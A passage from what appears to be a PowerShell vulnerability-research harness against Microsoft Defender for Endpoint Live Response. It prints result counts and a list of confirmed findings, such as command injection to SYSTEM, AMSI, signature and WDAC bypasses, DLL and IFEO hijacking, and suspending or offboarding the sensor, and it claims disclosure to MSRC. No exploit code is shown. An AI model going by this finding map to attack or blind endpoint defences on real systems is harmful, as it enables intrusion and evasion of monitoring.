    Write-Host "  Section $($s.PadLeft(2)): $($d.total) tests | PASS=$($d.pass) FAIL=$($d.fail) SKIP=$($d.skip)"
}
Write-Host ''
Write-Host 'KEY FINDINGS CONFIRMED:'
if ($Script:Results['4.01_semi_whoami'].Status -match 'PASS') { Write-Host '  [CRITICAL] F45: Args Semicolon Injection -> nt authority\system (zero upload)' }
if ($Script:Results['5.01_langmode_full'].Status -match 'PASS') { Write-Host '  [MEDIUM]   F56: FullLanguage hardcoded in wrapper' }
if ($Script:Results['5.02_amsi_not_loaded'].Status -match 'PASS') { Write-Host '  [HIGH]     F55: Zero AMSI in RunPsScript.dll' }
if ($Script:Results['5.03_execpol_bypass'].Status -match 'PASS') { Write-Host '  [HIGH]     F53: ExecutionPolicy=Bypass hardcoded' }
if ($Script:Results['2.12_path_traversal'].HttpStatus -eq 500) { Write-Host '  [MEDIUM]   F51: HTTP 500 DoS on path traversal' }
if ($Script:Results['5.07_extension_bypass'].Status -match '201') { Write-Host '  [MEDIUM]   F54: Extension bypass (.py/.txt execute as PS)' }
if ($Script:Results['4.08_zero_upload_recon'].Status -match 'PASS') { Write-Host '  [CRITICAL] F45: Full zero-upload recon via injection confirmed' }
if ($Script:Results['9.01_dc_sig_bypass'].Status -match 'PASS') { Write-Host '  [HIGH]     F47: DC script Authenticode bypass â€" SIG_ENFORCED=NO' }
if ($Script:Results['9.02_dc_integrity_absent'].Status -match 'PASS') { Write-Host '  [HIGH]     F57: DC package zero integrity' }
if ($Script:Results['9.03_modpath_writable'].Output -match 'WRITE=True') { Write-Host '  [HIGH]     F58: PSModulePath writable as SYSTEM' }
if ($Script:Results['9.04b_cim_trigger'].Status -match 'PASS') { Write-Host '  [HIGH]     F48: CimCmdlets shadow import hijack' }
if ($Script:Results['9.05b_types_trigger'].Status -match 'PASS') { Write-Host '  [MEDIUM]   F49: Types.ps1xml code execution' }
if ($Script:Results['10.03_transcript_forgery'].Status -match 'PASS') { Write-Host '  [MEDIUM]   F60: Transcript forgery â€" evidence tampering' }
if ($Script:Results['6.10_dll_hijack_candidates'].Status -match 'PASS') { Write-Host '  [HIGH]     F59: 16 DLL hijack candidates in ATP dir' }
# Expansion targets
if ($Script:Results['14.01_wrapper_extract'].Status -match 'PASS') { Write-Host '  [NEW]      F61: Full wrapper template extracted from DLL' }
if ($Script:Results['14.02_dll_plant'].Status -match 'PASS') { Write-Host '  [NEW]      F62: Delay-load DLL plant in writable CWD' }
if ($Script:Results['14.03_wdac_bypass'].Status -match 'PASS') { Write-Host '  [NEW]      F63: WDAC bypass â€" FullLanguage despite active policies' }
if ($Script:Results['14.06_ifeo'].Status -match 'PASS') { Write-Host '  [NEW]      F66: IFEO abuse â€" registry writable as SYSTEM' }
if ($Script:Results['14.09_odata_depth'].Status -match 'ODATA') { Write-Host '  [NEW]      F69: OData injection depth - tenant-wide data exposure' }
if ($Script:Results['14.10_senseir_suspend'].Status -match 'PASS') { Write-Host '  [NEW]      F70: SenseIR suspendable from LR session' }
if ($Script:Results['14.12_ifeo_chain'].Status -match 'PASS') { Write-Host '  [NEW]      F66+: IFEO debugger chain - planted and cleaned' }
if ($Script:Results['14.13_custom_playbook'].Status -match '200|201') { Write-Host '  [CRITICAL] Undocumented RunCustomPlaybook endpoint accessible!' }
if ($Script:Results['14.15_offboard_probe'].Status -match '200|201') { Write-Host '  [CRITICAL] Machine offboarding via API accepted!' }
if ($Script:Results['14.17_isolate_probe'].Status -match '200|201') { Write-Host '  [HIGH]     Machine isolation via API accepted (cancelled immediately)!' }
# Execution methods summary
$methodsPassed = ($Script:Results.Keys | Where-Object { $_ -match '^11\.' -and $Script:Results[$_].Status -match 'PASS' }).Count
Write-Host "  [METHODS]  $methodsPassed/20 direct execution methods confirmed (Section 11)"

Write-Host ''
$outPath = Save-Results
Write-Host "Results: $outPath"
Write-Host '============================================================'
Write-Host 'AUTHORIZED RESEARCH â€" All findings reported to Microsoft MSRC'
Write-Host 'Researcher: Alex Kefallonitis'
Write-Host '============================================================'
